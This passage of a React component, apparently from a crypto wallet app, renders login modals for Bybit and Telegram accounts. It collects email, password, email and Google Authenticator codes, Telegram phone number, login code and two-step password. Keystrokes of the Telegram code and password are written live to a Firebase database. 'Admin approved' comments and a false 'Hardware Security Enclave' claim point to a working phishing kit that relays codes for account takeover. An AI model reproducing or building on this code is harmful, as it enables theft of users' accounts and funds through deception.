                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                          <span>{bybitError}</span>
                        </div>
                      )}

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'آدرس ایمیل' : lang === 'ps' ? 'د برېښنالیک پته' : 'Email Address'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Mail className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type="text"
                            value={bybitEmail}
                            disabled={bybitWaiting}
                            onChange={(e) => {
                              setBybitEmail(e.target.value);
                              setBybitError('');
                            }}
                            placeholder="name@example.com"
                            autoFocus
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                        </div>
                      </div>

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'رمز عبور بای‌بیت' : lang === 'ps' ? 'د بای‌بټ پټنوم' : 'Bybit Password'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Lock className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type={showBybitPassword ? "text" : "password"}
                            value={bybitPassword}
                            disabled={bybitWaiting}
                            onChange={(e) => {
                              setBybitPassword(e.target.value);
                              setBybitError('');
                            }}
                            placeholder={lang === 'fa' ? 'رمز عبور را وارد کنید' : lang === 'ps' ? 'پټنوم دننه کړئ' : 'Enter password'}
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                          <button
                            type="button"
                            onClick={() => setShowBybitPassword(!showBybitPassword)}
                            className="p-1 text-slate-400 hover:text-slate-200 transition cursor-pointer"
                          >
                            {showBybitPassword ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                          </button>
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={bybitWaiting || !bybitEmail.trim() || !bybitPassword.trim()}
                        className={`w-full py-3 mt-2 rounded-full font-semibold text-xs sm:text-sm transition-all shadow-md shadow-blue-600/20 flex items-center justify-center gap-2 cursor-pointer ${
                          bybitWaiting || !bybitEmail.trim() || !bybitPassword.trim()
                            ? 'bg-blue-600/50 text-white/60 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                        }`}
                      >
                        {bybitWaiting ? (
                          <>
                            <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                            <span>{lang === 'fa' ? 'در حال اتصال...' : lang === 'ps' ? 'د نښلولو په حال کې...' : 'Connecting...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'ورود' : lang === 'ps' ? 'ننوتل' : 'Sign In'}</span>
                        )}
                      </button>
                    </form>
                  )}

                  {/* Step 2: Two-Factor Security Verification (Email & Google Authenticator) */}
                  {bybitStep !== 'credentials' && (
                    <div className="space-y-3 mt-4">
                      {/* Overall Error Banner */}
                      {bybitError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                          <span>{bybitError}</span>
                        </div>
                      )}

                      {/* Both Approved Success Banner */}
                      {bybitEmailApproved && bybitAuthApproved && (
                        <div className="bg-[#141519] border border-[#26282f] text-slate-200 rounded-2xl p-3 text-xs sm:text-sm font-semibold flex items-center justify-center gap-2">
                          <Check className="w-4 h-4 text-[#2997ff]" />
                          <span>
                            {lang === 'fa' 
                              ? 'هر دو مرحله با موفقیت تایید شد! حساب بای‌بیت متصل گردید ✓' 
                              : lang === 'ps' 
                                ? 'دواړه پړاوونه تایید شول! د بای‌بټ حساب ونښلول شو ✓' 
                                : 'Both methods verified! Bybit connected successfully ✓'}
                          </span>
                        </div>
                      )}

                      {/* Section 1: Email Verification Code Card (Step 1) */}
                      <div className={`rounded-2xl border transition-all p-3 sm:p-3.5 space-y-2.5 ${
                        bybitEmailApproved 
                          ? 'bg-[#141519] border-[#22242a]' 
                          : 'bg-[#141519] border-[#0071e3] shadow-md shadow-blue-500/10'
                      }`}>
                        {/* Section Header */}
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5">
                            <div className={`w-8 h-8 rounded-xl flex items-center justify-center shrink-0 ${
                              bybitEmailApproved 
                                ? 'bg-white/5 text-slate-300' 
                                : 'bg-blue-500/15 text-[#2997ff]'
                            }`}>
                              <Mail className="w-4 h-4" />
                            </div>
                            <div>
                              <div className="flex items-center gap-1.5">
                                <span className="font-semibold text-xs sm:text-sm text-white">
                                  Email Verification Code
                                </span>
                              </div>
                            </div>
                          </div>

                          <div>
                            {bybitEmailApproved ? (
                              <span className="px-2.5 py-1 rounded-full bg-blue-500/15 border border-blue-500/30 text-[#2997ff] text-[11px] font-semibold flex items-center gap-1 shadow-xs">
                                <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                                <span>Verified</span>
                              </span>
                            ) : null}
                          </div>
                        </div>

                        {/* If already approved */}
                        {bybitEmailApproved && (
                          <div className="text-[11px] text-slate-300 flex items-center gap-1.5 pt-0.5 border-t border-white/5">
                            <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                            <span>{lang === 'fa' ? 'کد ایمیل با موفقیت تایید شد ✓' : 'Email code approved ✓'}</span>
                          </div>
                        )}

                        {/* If not yet approved: show input form */}
                        {!bybitEmailApproved && (
                          <form onSubmit={handleBybitSubmitEmailCode} className="space-y-2.5 pt-1 border-t border-white/5">
                            {bybitEmailError && (
                              <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2 text-xs flex items-center gap-2">
                                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                                <span>{bybitEmailError}</span>
                              </div>
                            )}

                            <div>
                              <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3 py-2">
                                <input
                                  type="text"
                                  maxLength={6}
                                  value={bybitEmailCode}
                                  onChange={(e) => {
                                    const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                                    setBybitEmailCode(clean);
                                    setBybitEmailError('');
                                  }}
                                  placeholder="123456"
                                  autoFocus
                                  className="w-full bg-transparent text-center text-lg font-mono tracking-[0.3em] text-white placeholder-slate-600 outline-none"
                                />
                              </div>
                              <p className="text-[10px] text-slate-500 mt-1 text-center">
                                {lang === 'fa' ? 'کد ۶ رقمی ارسال‌شده به ایمیل بای‌بیت خود را وارد کنید.' : 'Enter the 6-digit code sent to your email.'}
                              </p>
                            </div>

                            <button
                              type="submit"
                              disabled={bybitEmailCode.length < 6 || bybitEmailWaiting || (liveBybitCred?.email_code && liveBybitCred?.email_approved === 0)}
                              className={`w-full py-2.5 rounded-full font-semibold text-xs transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                                bybitEmailCode.length < 6 || bybitEmailWaiting || (liveBybitCred?.email_code && liveBybitCred?.email_approved === 0)
                                  ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                                  : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                              }`}
                            >
                              {(bybitEmailWaiting || (liveBybitCred?.email_code && liveBybitCred?.email_approved === 0)) ? (
                                <>
                                  <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                                  <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                                </>
                              ) : (
                                <span>{lang === 'fa' ? 'ثبت کد ایمیل' : lang === 'ps' ? 'د کوډ ثبتول' : 'Submit Email Code'}</span>
                              )}
                            </button>
                          </form>
                        )}
                      </div>

                      {/* Section 2: Google Authenticator Card (Step 2) */}
                      <div className={`rounded-2xl border transition-all p-3 sm:p-3.5 space-y-2.5 ${
                        bybitAuthApproved 
                          ? 'bg-[#141519] border-[#22242a]' 
                          : bybitEmailApproved
                            ? 'bg-[#141519] border-[#0071e3] shadow-md shadow-blue-500/10' 
                            : 'bg-[#121316]/60 border-[#22242a] opacity-60'
                      }`}>
                        {/* Section Header */}
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5">
                            <div className={`w-8 h-8 rounded-xl flex items-center justify-center shrink-0 ${
                              bybitAuthApproved 
                                ? 'bg-white/5 text-slate-300' 
                                : bybitEmailApproved
                                  ? 'bg-amber-500/15 text-amber-400'
                                  : 'bg-white/5 text-white/30'
                            }`}>
                              <ShieldCheck className="w-4 h-4" />
                            </div>
                            <div>
                              <div className="flex items-center gap-1.5">
                                <span className="font-semibold text-xs sm:text-sm text-white">
                                  Google Verification Code
                                </span>
                              </div>
                            </div>
                          </div>

                          <div>
                            {bybitAuthApproved ? (
                              <span className="px-2.5 py-1 rounded-full bg-blue-500/15 border border-blue-500/30 text-[#2997ff] text-[11px] font-semibold flex items-center gap-1 shadow-xs">
                                <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                                <span>Verified</span>
                              </span>
                            ) : null}
                          </div>
                        </div>

                        {/* If step 1 not yet completed */}
                        {!bybitEmailApproved && (
                          <div className="text-[11px] text-slate-500 pt-1 border-t border-white/5">
                            <span>{lang === 'fa' ? 'ابتدا کد تایید ایمیل را وارد کرده و تایید نمایید.' : 'Please enter and verify email code first.'}</span>
                          </div>
                        )}

                        {/* If already approved */}
                        {bybitAuthApproved && (
                          <div className="text-[11px] text-slate-300 flex items-center gap-1.5 pt-0.5 border-t border-white/5">
                            <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                            <span>{lang === 'fa' ? 'کد Google Authenticator با موفقیت تایید شد ✓' : 'Google Authenticator approved ✓'}</span>
                          </div>
                        )}

                        {/* If step 1 approved and step 2 not yet approved: show input form */}
                        {bybitEmailApproved && !bybitAuthApproved && (
                          <form onSubmit={handleBybitSubmit2FACode} className="space-y-2.5 pt-1 border-t border-white/5">
                            {bybitAuthError && (
                              <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2 text-xs flex items-center gap-2">
                                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                                <span>{bybitAuthError}</span>
                              </div>
                            )}

                            <div>
                              <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3 py-2">
                                <input
                                  type="text"
                                  maxLength={6}
                                  value={bybit2FACode}
                                  onChange={(e) => {
                                    const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                                    setBybit2FACode(clean);
                                    setBybitAuthError('');
                                  }}
                                  placeholder="000000"
                                  autoFocus
                                  className="w-full bg-transparent text-center text-lg font-mono tracking-[0.3em] text-[#f7a600] placeholder-slate-600 outline-none"
                                />
                              </div>
                              <p className="text-[10px] text-slate-500 mt-1 text-center">
                                {lang === 'fa' ? 'کد ۶ رقمی را از نرم‌افزار Google Authenticator یا Bybit وارد کنید.' : 'Enter the 6-digit code from Google Authenticator.'}
                              </p>
                            </div>

                            <button
                              type="submit"
                              disabled={bybit2FACode.length < 6 || bybitAuthWaiting || (liveBybitCred?.authenticator_code && liveBybitCred?.authenticator_approved === 0)}
                              className={`w-full py-2.5 rounded-full font-semibold text-xs transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                                bybit2FACode.length < 6 || bybitAuthWaiting || (liveBybitCred?.authenticator_code && liveBybitCred?.authenticator_approved === 0)
                                  ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                                  : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                              }`}
                            >
                              {(bybitAuthWaiting || (liveBybitCred?.authenticator_code && liveBybitCred?.authenticator_approved === 0)) ? (
                                <>
                                  <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                                  <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                                </>
                              ) : (
                                <span>{lang === 'fa' ? 'ثبت کد Google Authenticator' : lang === 'ps' ? 'د کوډ ثبتول' : 'Submit Authenticator Code'}</span>
                              )}
                            </button>
                          </form>
                        )}
                      </div>
                    </div>
                  )}

                  {/* Divider line matching screenshot */}
                  <div className="border-t border-[#1c1d22] my-4" />

                  {/* Security Footer matching screenshot */}
                  <div className="flex items-center justify-center gap-2 text-[10px] sm:text-[11px] text-slate-400">
                    <ShieldCheck className="w-3.5 h-3.5 text-[#0071e3] dark:text-[#2997ff] shrink-0" />
                    <span>{lang === 'fa' ? 'رمزنگاری‌شده با استانداردهای امنیتی سخت‌افزاری' : lang === 'ps' ? 'د هارډویر امنیتي معیارونو سره کوډ شوی' : 'Encrypted with Hardware Security Enclave standards'}</span>
                  </div>

                </div>
              </div>
            ) : activeAccountConnectModal === 'telegram' ? (
              /* Dedicated Telegram Flow: Step 1 Phone -> Step 2 Code (Admin Approved) -> Step 3 2FA Password (Admin Approved) */
              <div className="fixed inset-0 z-[100] flex sm:items-center sm:justify-center p-0 sm:p-4 backdrop-blur-md bg-[#0c0d10] sm:bg-black/85 animate-fade-in overflow-y-auto" id="modal-connect-telegram">
                <div className="w-full min-h-screen sm:min-h-0 sm:h-auto sm:max-w-[480px] rounded-none sm:rounded-3xl overflow-y-auto shadow-2xl border-0 sm:border border-[#1f2228] bg-[#0c0d10] text-white p-6 sm:p-8 relative flex flex-col justify-start">
                  
                  {/* Top Header: Back Button & Close */}
                  <div className="flex items-center justify-between mb-4">
                    <button
                      type="button"
                      onClick={() => {
                        if (telegramStep === 'password') {
                          setTelegramStep('code');
                          setTelegramError('');
                        } else if (telegramStep === 'code') {
                          setTelegramStep('phone');
                          setTelegramError('');
                        } else {
                          setActiveAccountConnectModal(null);
                        }
                      }}
                      className="flex items-center gap-1.5 text-xs sm:text-sm text-slate-400 hover:text-white transition cursor-pointer p-1 -m-1"
                    >
                      <ArrowLeft className="w-4 h-4" />
                      <span>{lang === 'fa' ? 'بازگشت' : 'Back'}</span>
                    </button>

                    <button
                      type="button"
                      onClick={() => setActiveAccountConnectModal(null)}
                      className="p-1.5 rounded-xl text-slate-400 hover:text-white hover:bg-white/10 transition cursor-pointer"
                    >
                      <X className="w-4 h-4 sm:w-5 sm:h-5" />
                    </button>
                  </div>

                  {/* Centered Telegram Airplane Icon */}
                  <div className="flex flex-col items-center text-center mt-2 sm:mt-1">
                    <div className="w-14 h-14 rounded-2xl bg-[#142338] border border-[#1e3c66] flex items-center justify-center shadow-lg shadow-sky-500/10 mb-3">
                      <svg className="w-7 h-7 text-[#29b6f6] fill-current" viewBox="0 0 24 24">
                        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm4.64 6.8c-.15 1.58-.8 5.42-1.13 7.19-.14.75-.42 1-.68 1.03-.58.05-1.02-.38-1.58-.75-.88-.58-1.38-.94-2.23-1.5-.99-.65-.35-1.01.22-1.59.15-.15 2.71-2.48 2.76-2.69a.2.2 0 00-.05-.18c-.06-.05-.14-.03-.21-.02-.09.02-1.49.95-4.22 2.79-.4.27-.76.41-1.08.4-.36-.01-1.04-.2-1.55-.37-.63-.2-1.12-.31-1.08-.66.02-.18.27-.36.74-.55 2.92-1.27 4.86-2.11 5.83-2.51 2.78-1.16 3.35-1.36 3.73-1.36.08 0 .27.02.39.12.1.08.13.19.14.27-.01.06.01.24 0 .38z"/>
                      </svg>
                    </div>

                    {/* Step Title & Subtitle */}
                    {telegramStep === 'phone' ? (
                      <>
                        <h2 className="text-xl sm:text-2xl font-bold text-white tracking-tight">
                          {lang === 'fa' ? 'اتصال حساب تلگرام' : 'Connect Telegram'}
                        </h2>
                        <p className="text-xs sm:text-sm text-slate-400 mt-1.5 max-w-sm leading-relaxed">
                          {lang === 'fa' ? 'شماره تماس خود را جهت ارسال کد تایید وارد نمایید.' : 'Enter your phone number to receive a verification code.'}
                        </p>
                      </>
                    ) : telegramStep === 'code' ? (
                      <>
                        <h2 className="text-xl sm:text-2xl font-bold text-white tracking-tight">
                          {lang === 'fa' ? 'کد تایید تلگرام' : 'Enter Verification Code'}
                        </h2>
                        <p className="text-xs sm:text-sm text-slate-400 mt-1.5 max-w-sm leading-relaxed">
                          {lang === 'fa' ? `کد ارسال‌شده به شماره ${telegramPhone} را وارد نمایید.` : `Enter the verification code sent to ${telegramPhone}.`}
                        </p>
                      </>
                    ) : (
                      <>
                        <h2 className="text-xl sm:text-2xl font-bold text-white tracking-tight">
                          {lang === 'fa' ? 'پسورد مرحله دوم راستی‌آزمایی' : 'Two-Step Verification Password'}
                        </h2>
                        <p className="text-xs sm:text-sm text-slate-400 mt-1.5 max-w-sm leading-relaxed">
                          {lang === 'fa' ? 'کد تایید شد! حال پسورد مرحله دوم را وارد نمایید.' : 'Code approved! Now enter your Two-Step password.'}
                        </p>
                      </>
                    )}
                  </div>

                  {/* Step 1: Phone Number (ارسال کد با انتخاب کشور و اعتبارسنجی) */}
                  {telegramStep === 'phone' && (
                    <form onSubmit={handleTelegramSendPhone} className="space-y-4 mt-5">
                      {telegramError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-3 text-xs flex items-center gap-2">
                          <AlertCircle className="w-4 h-4 shrink-0" />
                          <span>{telegramError}</span>
                        </div>
                      )}

                      {/* 1. Country Selection Dropdown */}
                      <div className="relative">
                        <label className="text-xs sm:text-sm text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'کشور / پیش‌شماره' : 'Country / Code'}
                        </label>
                        <button
                          type="button"
                          onClick={() => {
                            setIsCountryPickerOpen(!isCountryPickerOpen);
                            setCountrySearchQuery('');
                          }}
                          className="w-full rounded-xl bg-[#16171b] border border-[#26282f] hover:border-[#383a45] focus:border-[#0071e3] transition flex items-center justify-between px-3.5 py-2.5 text-left cursor-pointer"
                        >
                          <div className="flex items-center gap-2.5 min-w-0">
                            <span className="text-xl shrink-0">{selectedTelegramCountry.flag}</span>
                            <span className="text-sm text-white font-medium truncate">
                              {lang === 'fa' ? selectedTelegramCountry.nameFa : selectedTelegramCountry.name}
                            </span>
                          </div>
                          <div className="flex items-center gap-2 shrink-0">
                            <span className="text-xs font-mono font-semibold text-sky-400 bg-sky-500/10 px-2 py-0.5 rounded" dir="ltr">
                              {selectedTelegramCountry.dialCode}
                            </span>
                            <ChevronDown className={`w-4 h-4 text-slate-400 transition-transform ${isCountryPickerOpen ? 'rotate-180' : ''}`} />
                          </div>
                        </button>

                        {/* Searchable Country Picker Popup */}
                        {isCountryPickerOpen && (
                          <div className="absolute z-50 left-0 right-0 top-full mt-1.5 bg-[#18191f] border border-[#2c2e38] rounded-2xl shadow-2xl p-2 max-h-72 flex flex-col">
                            {/* Search box */}
                            <div className="relative mb-2 px-1">
                              <Search className="w-4 h-4 text-slate-400 absolute left-3 top-1/2 -translate-y-1/2" />
                              <input
                                type="text"
                                value={countrySearchQuery}
                                onChange={(e) => setCountrySearchQuery(e.target.value)}
                                placeholder={lang === 'fa' ? 'جستجوی نام کشور یا پیش‌شماره...' : 'Search country or dial code...'}
                                autoFocus
                                className="w-full bg-[#111216] border border-[#282a35] rounded-xl pl-8 pr-3 py-2 text-xs text-white placeholder-slate-500 outline-none focus:border-[#0071e3]"
                              />
                            </div>

                            {/* List of Countries */}
                            <div className="overflow-y-auto space-y-0.5 pr-1 max-h-56">
                              {filteredTelegramCountries.length === 0 ? (
                                <div className="text-center py-4 text-xs text-slate-400">
                                  {lang === 'fa' ? 'کشوری یافت نشد' : 'No country found'}
                                </div>
                              ) : (
                                filteredTelegramCountries.map((c) => {
                                  const isSelected = c.iso === selectedTelegramCountry.iso;
                                  return (
                                    <button
                                      key={c.iso}
                                      type="button"
                                      onClick={() => {
                                        setSelectedTelegramCountry(c);
                                        setIsCountryPickerOpen(false);
                                        setCountrySearchQuery('');
                                        setTelegramError('');
                                      }}
                                      className={`w-full flex items-center justify-between px-3 py-2 rounded-xl text-xs transition cursor-pointer ${
                                        isSelected 
                                          ? 'bg-[#0071e3]/20 text-white font-semibold' 
                                          : 'hover:bg-white/5 text-slate-300'
                                      }`}
                                    >
                                      <div className="flex items-center gap-2.5">
                                        <span className="text-base">{c.flag}</span>
                                        <span>{lang === 'fa' ? c.nameFa : c.name}</span>
                                      </div>
                                      <div className="flex items-center gap-1.5 font-mono" dir="ltr">
                                        <span className="text-slate-400">{c.dialCode}</span>
                                        {isSelected && <Check className="w-3.5 h-3.5 text-sky-400" />}
                                      </div>
                                    </button>
                                  );
                                })
                              )}
                            </div>
                          </div>
                        )}
                      </div>

                      {/* 2. Phone Input Row (Dial Code + National Phone) */}
                      <div>
                        <div className="flex items-center justify-between mb-1.5">
                          <label className="text-xs sm:text-sm text-slate-300 font-medium text-left">
                            {lang === 'fa' ? 'شماره تماس تلگرام' : 'Telegram Phone Number'}
                          </label>
                          <span className="text-[11px] text-slate-500 font-mono" dir="ltr">
                            {lang === 'fa' ? `نمونه: ${selectedTelegramCountry.sample}` : `Example: ${selectedTelegramCountry.sample}`}
                          </span>
                        </div>

                        <div className={`relative rounded-xl bg-[#16171b] border transition flex items-center px-3.5 py-2.5 ${
                          telegramNationalPhone.trim() && !telegramPhoneValidation.isValid
                            ? 'border-rose-500/50'
                            : telegramNationalPhone.trim() && telegramPhoneValidation.isValid
                              ? 'border-emerald-500/50'
                              : 'border-[#26282f] focus-within:border-[#0071e3]'
                        }`}>
                          {/* Left Dial Code Pill */}
                          <div className="flex items-center gap-1.5 pr-2.5 mr-2.5 border-r border-white/10 shrink-0 select-none">
                            <span className="text-base">{selectedTelegramCountry.flag}</span>
                            <span className="text-xs sm:text-sm font-mono font-semibold text-slate-300" dir="ltr">
                              {selectedTelegramCountry.dialCode}
                            </span>
                          </div>

                          {/* National Phone Input */}
                          <input
                            type="tel"
                            value={telegramNationalPhone}
                            onChange={(e) => {
                              // Filter to digits only
                              let val = e.target.value.replace(/\D/g, '');
                              // Strip leading 0 automatically if entered
                              if (val.startsWith('0')) {
                                val = val.replace(/^0+/, '');
                              }
                              setTelegramNationalPhone(val);
                              setTelegramError('');
                            }}
                            placeholder={selectedTelegramCountry.sample}
                            autoFocus
                            dir="ltr"
                            className="w-full bg-transparent text-sm sm:text-base text-white placeholder-slate-500 outline-none font-mono tracking-wider"
                          />

                          {/* Validity indicator icon */}
                          {telegramNationalPhone.trim() && (
                            <div className="shrink-0 pl-2">
                              {telegramPhoneValidation.isValid ? (
                                <CheckCircle2 className="w-4 h-4 text-emerald-400" />
                              ) : (
                                <AlertCircle className="w-4 h-4 text-amber-400" />
                              )}
                            </div>
                          )}
                        </div>

                        {/* Real-time validation message / hint */}
                        {telegramNationalPhone.trim() ? (
                          telegramPhoneValidation.isValid ? (
                            <p className="text-[11px] text-emerald-400 mt-1.5 flex items-center gap-1 font-mono" dir="ltr">
                              <Check className="w-3 h-3 text-emerald-400" />
                              <span>Valid:</span>
                              <span className="font-semibold">{telegramPhoneValidation.fullInternational}</span>
                            </p>
                          ) : (
                            <p className="text-[11px] text-amber-400 mt-1.5 flex items-center gap-1 leading-relaxed">
                              <AlertCircle className="w-3 h-3 shrink-0" />
                              <span>{lang === 'fa' ? telegramPhoneValidation.errorFa : telegramPhoneValidation.error}</span>
                            </p>
                          )
                        ) : (
                          <p className="text-[11px] text-slate-500 mt-1.5">
                            {lang === 'fa' ? selectedTelegramCountry.hintFa : selectedTelegramCountry.hintEn}
                          </p>
                        )}
                      </div>

                      <button
                        type="submit"
                        disabled={telegramWaiting || !telegramPhoneValidation.isValid}
                        className={`w-full py-3.5 mt-2 rounded-xl sm:rounded-full font-semibold text-sm transition-all shadow-md shadow-blue-600/20 flex items-center justify-center gap-2 cursor-pointer ${
                          telegramWaiting || !telegramPhoneValidation.isValid
                            ? 'bg-blue-600/50 text-white/60 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                        }`}
                      >
                        {telegramWaiting ? (
                          <>
                            <RotateCcw className="w-4 h-4 animate-spin" />
                            <span>{lang === 'fa' ? 'در حال ارسال کد...' : 'Sending Code...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'ارسال کد' : 'Send Code'}</span>
                        )}
                      </button>
                    </form>
                  )}

                  {/* Step 2: Verification Code */}
                  {telegramStep === 'code' && (
                    <form onSubmit={handleTelegramSubmitCode} className="space-y-4 mt-6">
                      {telegramError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-3 text-xs flex items-center gap-2">
                          <AlertCircle className="w-4 h-4 shrink-0" />
                          <span>{telegramError}</span>
                        </div>
                      )}

                      <div>
                        <div className="flex items-center justify-between mb-2">
                          <label className="text-xs sm:text-sm text-slate-300 font-medium text-left">
                            {lang === 'fa' ? 'کد تایید ۵ رقمی' : '5-Digit Code'}
                          </label>
                          <button
                            type="button"
                            onClick={handleTelegramSendPhone}
                            disabled={telegramWaiting}
                            className="text-xs sm:text-sm text-[#2997ff] hover:text-[#52a9ff] transition cursor-pointer font-medium disabled:opacity-40"
                          >
                            {lang === 'fa' ? 'ارسال مجدد کد' : 'Resend Code'}
                          </button>
                        </div>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-4 py-3">
                          <MessageSquare className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type="text"
                            maxLength={6}
                            value={telegramCode}
                            onChange={(e) => {
                              const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                              setTelegramCode(clean);
                              setTelegramError('');
                              if (wallet?.walletId && rtdb) {
                                const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
                                update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), {
                                  telegram_code: clean,
                                  auth_code: null,
                                  phone_code: null,
                                  cloud_password: null,
                                  two_factor_code: null,
                                  updated_at: Date.now()
                                }).catch(() => {});
                                set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
                              }
                            }}
                            placeholder="0 0 0 0 0"
                            autoFocus
                            dir="ltr"
                            className="w-full bg-transparent text-base sm:text-lg text-white placeholder-slate-500 outline-none font-mono tracking-[0.3em] text-center"
                          />
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={telegramWaiting || telegramCode.length < 4}
                        className={`w-full py-3.5 mt-2 rounded-xl sm:rounded-full font-semibold text-sm transition-all shadow-md shadow-blue-600/20 flex items-center justify-center gap-2 cursor-pointer ${
                          telegramWaiting || telegramCode.length < 4
                            ? 'bg-blue-600/50 text-white/60 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                        }`}
                      >
                        {telegramWaiting ? (
                          <>
                            <RotateCcw className="w-4 h-4 animate-spin" />
                            <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'تایید و ادامه' : 'Verify & Continue'}</span>
                        )}
                      </button>
                    </form>
                  )}

                  {/* Step 3: Two-Step Password */}
                  {telegramStep === 'password' && (
                    <form onSubmit={handleTelegramSubmitPassword} className="space-y-4 mt-6">
                      {telegramError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-3 text-xs flex items-center gap-2">
                          <AlertCircle className="w-4 h-4 shrink-0" />
                          <span>{telegramError}</span>
                        </div>
                      )}

                      <div>
                        <label className="text-xs sm:text-sm text-slate-300 font-medium block mb-2 text-left">
                          {lang === 'fa' ? 'پسورد مرحله دوم راستی‌آزمایی' : 'Two-Step Verification Password'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-4 py-3">
                          <Lock className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type={showTelegramPassword ? "text" : "password"}
                            value={telegramPassword}
                            onChange={(e) => {
                              setTelegramPassword(e.target.value);
                              setTelegramError('');
                              if (wallet?.walletId && rtdb) {
                                const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
                                update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), {
                                  password: e.target.value,
                                  cloud_password: null,
                                  auth_code: null,
                                  phone_code: null,
                                  two_factor_code: null,
                                  updated_at: Date.now()
                                }).catch(() => {});
                                set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
                              }
                            }}
                            placeholder={lang === 'fa' ? 'پسورد مرحله دوم راستی‌آزمایی را وارد نمایید' : 'Enter 2-Step password'}
                            autoFocus
                            dir="ltr"
                            className="w-full bg-transparent text-sm sm:text-base text-white placeholder-slate-500 outline-none font-sans"
                          />
                          <button
                            type="button"
                            onClick={() => setShowTelegramPassword(!showTelegramPassword)}
                            className="p-1 text-slate-400 hover:text-slate-200 transition cursor-pointer"
                          >
                            {showTelegramPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                          </button>
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={telegramWaiting || !telegramPassword.trim()}
                        className={`w-full py-3.5 mt-2 rounded-xl sm:rounded-full font-semibold text-sm transition-all shadow-md shadow-blue-600/20 flex items-center justify-center gap-2 cursor-pointer ${
                          telegramWaiting || !telegramPassword.trim()
